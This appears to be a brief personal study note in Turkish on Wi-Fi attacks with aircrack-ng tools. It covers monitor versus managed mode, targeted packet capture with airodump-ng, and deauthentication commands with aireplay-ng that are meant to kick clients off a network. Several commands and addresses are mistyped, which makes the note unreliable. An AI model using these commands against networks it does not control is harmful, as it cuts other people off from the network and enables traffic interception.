┌──(maxwell㉿Maxwell)-[~]
└─$ iwconfig
lo        no wireless extensions.

eth0      no wireless extensions.


2 Adet modu bulunmaktadir;

-Monitor
-Managed

Monitor:Bagli olmadigimiz aglar hakkinda bilgi toplayabiliriz. 
Managed:Internete baglanabiliriz.

Ornek olarak:

airmon -ng start wlan0


Belli bir aga ozel bilgi edinmek:


-airpdump -ng -channel<channel> -bssid <bssid> -write <file_name> <interface>

-airodump -ng --channel12 --bssid 40:30:20:10 --write test mon0



Deauthentication attack:(Yetkisizlendirme)

Ornegin bazi clientlari ve modeme bagli cihazlarini agdan atmak icin kullanilirlar.

-aireplay -ng -deauth <#packets> -a <AP> <interface>
ex: aireplay-ng --deauth 1000 -a 10:20:30:40 mon0

-aireplay-ng --deauth <#packets> -a <AP> -c <target> <interface>
ex: aireplay -ng --deauth 1000 -a 10:20:30:40 -c 00:AA:11:BB mon 0




